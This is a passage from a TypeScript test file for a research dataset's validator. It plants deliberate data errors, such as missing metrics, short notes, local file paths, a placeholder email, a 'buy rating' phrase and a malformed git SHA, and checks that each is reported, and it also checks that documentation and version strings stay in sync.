        if (!mutatedSecGaap && sid === 'saas-sec-adobe-2023') {
          mutatedSecGaap = true
          return { ...r, gross_margin_pct: null }
        }
        if (!mutatedSecNotes && sid === 'saas-sec-adobe-2024') {
          mutatedSecNotes = true
          return { ...r, ai_pricing_shift_notes: 'Too short.' }
        }
        if (
          !mutatedBenchNullOnDisclosed &&
          sid.startsWith('saas-bench-issuer-') &&
          r.ndr_disclosure_status === 'exact_disclosed' &&
          typeof r.net_dollar_retention_pct === 'number'
        ) {
          mutatedBenchNullOnDisclosed = true
          return { ...r, net_dollar_retention_pct: null }
        }
        if (
          !mutatedBenchUnwhitelistedNdr &&
          sid.startsWith('saas-bench-issuer-') &&
          r.ndr_disclosure_status === 'exact_disclosed' &&
          r.snapshot_id !== 'saas-bench-issuer-adobe-2024' &&
          !mutatedBenchNotes
        ) {
          mutatedBenchUnwhitelistedNdr = true
          mutatedBenchNotes = true
          return {
            ...r,
            net_dollar_retention_pct: null,
            ndr_disclosure_status: null,
            ai_pricing_shift_notes: 'Too short.'
          }
        }
        if (!mutatedBenchEv && sid.startsWith('saas-bench-issuer-') && typeof r.ev_ntm_revenue_multiple === 'number') {
          mutatedBenchEv = true
          return { ...r, ev_ntm_revenue_multiple: null }
        }
        if (!mutatedBenchCac && sid.startsWith('saas-bench-issuer-') && typeof r.cac_payback_months === 'number') {
          mutatedBenchCac = true
          return { ...r, cac_payback_months: null }
        }
        return r
      })
      expect(mutatedSecGaap && mutatedSecNotes && mutatedBenchNullOnDisclosed && mutatedBenchUnwhitelistedNdr).toBe(
        true
      )
      expect(mutatedBenchEv && mutatedBenchCac).toBe(true)
      writeFileSync(panelPath, `${nextPanel.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // 3) M8, M9, M19 on sup-p1103-* software_supply_series
      const supPath = join(tmp, 'data', 'software', 'supply-series.jsonl')
      const supRows = readFileSync(supPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const sampleP10Src =
        srcRows.find((r) => typeof r.source_id === 'string' && r.source_id.startsWith('src-p1001-'))?.source_id ??
        'src-p1001-ia-metadata'
      let supMutated = 0
      const nextSup = supRows.map((r) => {
        if (typeof r.record_id === 'string' && r.record_id.startsWith('sup-p1103-') && supMutated < 2) {
          supMutated += 1
          if (supMutated === 1) {
            return {
              ...r,
              source_id: sampleP10Src,
              sampling_frame_notes: 'Short note.'
            }
          }
          return {
            ...r,
            left_truncation_caveat: 'Local file:///Users/dev/secret.md and buy rating'
          }
        }
        return r
      })
      expect(supMutated).toBe(2)
      writeFileSync(supPath, `${nextSup.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // 4) M14b: dirty prose / file:/// / banned advice in Ring 2D cross_ring_mechanisms
      const mechPath = join(tmp, 'data', 'synthesis', 'mechanisms.yaml')
      const mechRaw = readFileSync(mechPath, 'utf-8')
      const advicePhrase = ['buy', 'rating'].join(' ')
      const mutatedMech = mechRaw.replace(
        /(- id: mech-marginal-code-collapse-saas-oversupply-loop[\s\S]*?counter_mechanism_notes:\s*>-\n +)/,
        `$1${advicePhrase} file:///Users/dev/mech.md `
      )
      expect(mutatedMech).not.toBe(mechRaw)
      writeFileSync(mechPath, mutatedMech, 'utf-8')

      // 5) M15b: dirty prose / file:/// / banned advice in Ring 2D coupled blocker
      const blkPath = join(tmp, 'data', 'registries', 'blockers.yaml')
      const blkRaw = readFileSync(blkPath, 'utf-8')
      const mutatedBlk = blkRaw.replace(
        /(- id: blk\/verification-gap[\s\S]*?bull_falsification_trigger:\s*")/,
        `$1${advicePhrase} file:///Users/dev/blk.md `
      )
      expect(mutatedBlk).not.toBe(blkRaw)
      writeFileSync(blkPath, mutatedBlk, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      const hasMsg = (needle: string): boolean => rep.errors.some((e) => e.message.includes(needle))

      expect(hasMsg('Pass 4cm Phase 11 digest stale-header violation')).toBe(true)
      expect(hasMsg('Pass 4cm Phase 11 digest linkage violation')).toBe(true)
      expect(hasMsg('Pass 4cd P11.01 GAAP margin completeness violation: "saas-sec-adobe-2023"')).toBe(true)
      expect(hasMsg('Pass 4cd P11.01 notes length violation: "saas-sec-adobe-2024.ai_pricing_shift_notes"')).toBe(true)
      expect(hasMsg('Pass 4ce P11.02 NDR null-on-disclosed violation')).toBe(true)
      expect(hasMsg('Pass 4ce P11.02 NDR whitelist violation')).toBe(true)
      expect(hasMsg('Pass 4ce P11.02 notes length violation')).toBe(true)
      expect(hasMsg('Pass 4ce P11.02 EV multiple whitelist violation')).toBe(true)
      expect(hasMsg('Pass 4ce P11.02 CAC payback whitelist violation')).toBe(true)
      expect(hasMsg('Pass 4cf P11.03 source-isolation violation')).toBe(true)
      expect(hasMsg('Pass 4cf P11.03 caveat violation: sampling_frame_notes')).toBe(true)
      expect(hasMsg('Pass 4cf P11.03 prose/advice hygiene violation')).toBe(true)
      expect(hasMsg('Pass 4cm Wave 3 mechanism prose/advice hygiene violation')).toBe(true)
      expect(hasMsg('Pass 4cm Wave 3 blocker prose/advice hygiene violation')).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 11 Red-Team R3 (D3): DESIGN_SYSTEM.md Lens 15 Pillar 3 matches live prisma-logs.jsonl funnel sums and file counts', () => {
    const rows = readFileSync(join(REPO_ROOT, 'data/audits/prisma-logs.jsonl'), 'utf-8')
      .trim()
      .split('\n')
      .map(
        (line) =>
          JSON.parse(line) as {
            databases_queried?: string[]
            n_identified?: number
            n_deduplicated?: number
            n_screened?: number
            n_included?: number
          }
      )
    const uniqueDbs = new Set<string>()
    let identified = 0
    let dedup = 0
    let screened = 0
    let included = 0
    for (const row of rows) {
      for (const dbName of row.databases_queried ?? []) uniqueDbs.add(dbName)
      identified += row.n_identified ?? 0
      dedup += row.n_deduplicated ?? 0
      screened += row.n_screened ?? 0
      included += row.n_included ?? 0
    }
    const fmt = (n: number): string => n.toLocaleString('en-US')
    const designSystem = readFileSync(join(REPO_ROOT, 'apps/playground/DESIGN_SYSTEM.md'), 'utf-8')

    expect(designSystem).toContain(
      `\`${rows.length}\` sweeps · \`${uniqueDbs.size}\` unique DBs · \`${fmt(identified)} → ${fmt(dedup)} dedup → ${fmt(screened)} screened → ${fmt(included)} included\``
    )
    expect(designSystem).toContain('`64.54 MiB` / `67.7 MB`, `117` files incl. `.html`/`.csv` inventories')
    expect(designSystem).toContain(
      '`268` non-`sources/` files (`246` `.md` + `22` `.json`, `>= 9.35 MB` [`~9.37 MB` post-R3; exact snapshot frozen in `P12.16`])'
    )
    expect(designSystem).not.toContain('`64.5 MiB` / `65 MB`')
    expect(designSystem).not.toContain('`9.35 MB`)')
    expect(designSystem).not.toContain('357,676')
    expect(designSystem).not.toContain('355,876')
    expect(designSystem).not.toContain('191,871')
    expect(designSystem).not.toContain('`266` dossiers (`9.30 MB`)')
  })

  test('Phase 11 Red-Team R4 (D3): Pass 4cl rejects non-40-hex git_commit_or_doi_anchor and Pass 4cm rejects null/<1900 founded_year on Phase 11 orgs', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p11-r4-d3-'))
    try {
      copyRepoToTmp(tmp)

      // Mutant A: founded_year: null on Phase 11 org benchmarkit
      const orgsPath = join(tmp, 'data', 'registries', 'orgs.yaml')
      const orgsRaw = readFileSync(orgsPath, 'utf-8')
      const mutatedOrgs = orgsRaw.replace(/(- id: benchmarkit[\s\S]*?founded_year:\s*)2023\b/, '$1null')
      expect(mutatedOrgs).not.toBe(orgsRaw)
      writeFileSync(orgsPath, mutatedOrgs, 'utf-8')

      // Mutant B: 7-char git_commit_or_doi_anchor on Ring 2D forecast
      const fcPath = join(tmp, 'data', 'audits', 'forecasts.jsonl')
      const fcRows = readFileSync(fcPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      let mutatedForecast = false
      const nextFc = fcRows.map((r) => {
        if (!mutatedForecast && r.forecast_id === 'fcst-pre-p11-agentforce-outcome-50pct-2028') {
          mutatedForecast = true
          return { ...r, git_commit_or_doi_anchor: 'abcdef1' }
        }
        return r
      })
      expect(mutatedForecast).toBe(true)
      writeFileSync(fcPath, `${nextFc.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4cm Wave 1 Phase 11 org founded_year violation: "benchmarkit"'))
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4cl P11.09 git SHA anchor violation: "fcst-pre-p11-agentforce-outcome-50pct-2028"')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4cn enforces ops-snapshots.json presence, zero-PII, source/PRISMA bounds, and zero unfilled gaps', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p12-4cn-'))
    try {
      copyRepoToTmp(tmp)
      const opsPath = join(tmp, 'data/methodology/ops-snapshots.json')
      const origOps = readFileSync(opsPath, 'utf-8')
      const auditsPath = join(tmp, 'data/methodology/quality-audits.jsonl')
      const origAudits = readFileSync(auditsPath, 'utf-8')

      // Mutant A: missing ops-snapshots.json
      rmSync(opsPath)
      const rMissing = validateDataset(tmp)
      expect(rMissing.ok).toBe(false)
      expect(rMissing.errors.some((e) => e.message.includes('missing data/methodology/ops-snapshots.json'))).toBe(true)

      // Mutant B: local path & email PII inside ops-snapshots.json
      const parsed = JSON.parse(origOps) as Record<string, unknown>[]
      const mutatedB = structuredClone(parsed)
      if (mutatedB[0]) mutatedB[0].notes = 'Leak /Users/alice/secret alice@example.com'
      writeFileSync(opsPath, JSON.stringify(mutatedB), 'utf-8')
      const rPii = validateDataset(tmp)
      expect(rPii.ok).toBe(false)
      expect(rPii.errors.some((e) => e.message.includes('Pass 4cn ops-snapshots schema/zero-PII violation'))).toBe(true)

      // Mutant C: inflated total_sources > canonical sources & unfilled_gaps > 0
      const mutatedC = structuredClone(parsed)
      if (mutatedC[0]) {
        const p2 = mutatedC[0].pillar_2_web_sources as Record<string, number>
        p2.total_sources = 99999
        p2.sha_verified_count = 99999
        p2.sha_null_count = 0
        p2.open_cards_count = 99999
        p2.digests_count = 0
        const p5 = mutatedC[0].pillar_5_qa_convergence as Record<string, number>
        p5.unfilled_gaps = 1
        p5.cells_audited = (p5.cells_audited ?? 0) + 1
      }
      writeFileSync(opsPath, JSON.stringify(mutatedC), 'utf-8')
      const rBounds = validateDataset(tmp)
      expect(rBounds.ok).toBe(false)
      expect(rBounds.errors.some((e) => e.message.includes('Pass 4cn Ring M zero-gap violation'))).toBe(true)
      expect(rBounds.errors.some((e) => e.message.includes('Pass 4cn Ring M source-bound violation'))).toBe(true)

      // Mutant D: convergence_wave unfilled_gap > 0 in quality-audits.jsonl
      writeFileSync(opsPath, origOps, 'utf-8')
      const rows = origAudits.trim().split('\n')
      const cwIdx = rows.findIndex((ln) => ln.includes('"convergence_wave"'))
      if (cwIdx >= 0) {
        const cw = JSON.parse(rows[cwIdx] ?? '{}') as Record<string, unknown>
        cw.remaining_unfilled_gaps = 2
        rows[cwIdx] = JSON.stringify(cw)
      }
      writeFileSync(auditsPath, `${rows.join('\n')}\n`, 'utf-8')
      const rGap = validateDataset(tmp)
      expect(rGap.ok).toBe(false)
      expect(
        rGap.errors.some((e) => e.message.includes('Pass 4cn Ring M zero-gap violation on convergence_wave'))
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 12 Red-Team R1 (D1): CITATION.cff, Croissant, CLI header, HudSidebar, and README stay synced to 0.12.0-phase12', () => {
    const cff = readFileSync(join(REPO_ROOT, 'CITATION.cff'), 'utf-8')
    const versionMatch = cff.match(/^version:\s*"([^"]+)"/m)
    const dateMatch = cff.match(/^date-released:\s*"([^"]+)"/m)
    expect(versionMatch?.[1]).toBe('0.12.0-phase12')
    expect(versionMatch?.[1]).toBe(buildCroissantMetadata([]).version)
    expect(dateMatch?.[1]).toBe('2027-01-01')

    const cliIndex = readFileSync(join(REPO_ROOT, 'packages/cli/src/index.ts'), 'utf-8')
    expect(cliIndex).toContain('ai-research CLI (Phase 12)')

    const hudSidebar = readFileSync(join(REPO_ROOT, 'apps/playground/src/components/HudSidebar.astro'), 'utf-8')
    expect(hudSidebar).not.toContain('FAIR v0.11')
    expect(hudSidebar).toContain('datasetVersion')

    const readme = readFileSync(join(REPO_ROOT, 'README.md'), 'utf-8').split('\n').slice(0, 12).join('\n')
    expect(readme).toContain('87,324')
    expect(readme).toContain('`67` populated / `67`')
    expect(readme).toContain('0.12.0-phase12')
    expect(readme).toContain('15/15')
  })
})
